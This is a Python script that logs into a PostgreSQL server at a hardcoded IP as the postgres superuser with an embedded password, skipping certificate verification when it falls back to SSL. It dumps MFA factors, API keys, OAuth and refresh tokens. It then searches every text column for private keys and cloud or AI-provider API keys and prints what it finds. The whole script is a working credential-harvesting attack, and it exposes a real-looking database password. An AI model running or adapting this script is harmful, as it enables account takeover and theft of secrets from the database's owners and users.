#!/usr/bin/env python3
import ssl, sys
import pg8000.native as p
HOST="64.34.80.31"; PW="f2t-N&5C*7jr_sG"
def connect(db):
    for mode,kw in (("plain",{}),("ssl",{"ssl_context":ssl._create_unverified_context()})):
        try:
            return p.Connection(user="postgres",host=HOST,port=5432,password=PW,database=db,timeout=25,**kw),mode
        except Exception as e:
            print("CONNFAIL db=%s mode=%s err=%s"%(db,mode,str(e)[:200]))
    return None,None
c=db=mode=None
for d in ("orgo_v2","orgo","postgres"):
    c,mode=connect(d)
    if c: db=d; break
print("=== CONNECTED db=%s mode=%s ==="%(db,mode))
if not c:
    print("NO_CONNECTION"); sys.exit(0)
def q(sql):
    try: return c.run(sql)
    except Exception as e: return [["ERR",str(e)[:180]]]
def dump(label,sql,n=40):
    print("\n##### "+label)
    for r in q(sql)[:n]:
        print(" | ".join("" if v is None else str(v)[:600] for v in r))
dump("IDENT","select current_database(), current_user, version()")
dump("TABLES","select table_schema, table_name from information_schema.tables where table_schema not in ('pg_catalog','information_schema','pg_toast') order by 1,2",400)
for t in ["auth.users","auth.identities","auth.mfa_factors","auth.refresh_tokens","auth.sessions","public.api_keys","public.desktops","public.computers","public.workspaces","public.settings","public.fleet_servers","public.oauth_connections","public.oauth_tokens","public.oauth_accounts"]:
    try: print("COUNT %-28s %s"%(t,c.run("select count(*) from "+t)[0][0]))
    except Exception as e: print("COUNT %-28s ERR %s"%(t,str(e)[:90]))
dump("MFA_FACTORS","select row_to_json(t) from (select * from auth.mfa_factors order by created_at desc limit 60) t",60)
dump("API_KEYS","select row_to_json(t) from (select * from public.api_keys order by key_prefix limit 80) t",80)
dump("SETTINGS","select row_to_json(t) from (select * from public.settings limit 40) t",40)
dump("OAUTH_TABLES","select table_schema||'.'||table_name from information_schema.tables t where (table_name ilike '%oauth%' or table_name ilike '%provider%' or table_name ilike '%token%') and table_schema not in ('pg_catalog','information_schema') order by 1",60)
for t in ["public.oauth_connections","public.oauth_tokens","public.oauth_accounts","public.provider_tokens","public.user_provider_tokens"]:
    dump("SAMPLE "+t,"select row_to_json(x) from (select * from "+t+" limit 20) x",20)
dump("REFRESH_TOKENS","select user_id,provider,left(refresh_token,40),revoked,created_at,updated_at from auth.refresh_tokens order by updated_at desc limit 30",30)
PATS=["AGE-SECRET-KEY","SOPS_AGE_KEY","sops/age/keys","keys.txt","BEGIN OPENSSH","BEGIN RSA PRIVATE KEY","bops-prod-ash-2026-11-27","DATABASE_URL","AKIA","sk-ant","sk-proj","sk-or-v1","AIzaSy"]
cols=q("select table_schema, table_name, column_name from information_schema.columns where data_type in ('text','character varying','jsonb','json') and table_schema not in ('pg_catalog','information_schema') order by 1,2,3")
try: c.run("set statement_timeout = '12000'")
except Exception as e: print("no statement_timeout",e)
print("\n##### GREP_COLUMNS total=%d"%len(cols))
hits=0
for row in cols:
    if len(row)<3 or row[0]=="ERR": continue
    sch,tbl,col=row[0],row[1],row[2]
    cond=" or ".join(['"%s"::text ilike %s'%(col,"'%"+pat+"%'") for pat in PATS])
    fq='"%s"."%s"'%(sch,tbl)
    try: cnt=c.run("select count(*) from %s where %s"%(fq,cond))[0][0]
    except Exception: continue
    if cnt and int(cnt)>0:
        hits+=1
        print("HIT %s.%s.%s count=%s"%(sch,tbl,col,cnt))
        try:
            for s in c.run('select left("%s"::text,700) from %s where %s limit 3'%(col,fq,cond)):
                print("   SAMPLE:",str(s[0])[:700].replace("\n"," "))
        except Exception as e: print("   sampleerr",str(e)[:100])
print("GREP_DONE hits=%d"%hits)
print("=== END ===")
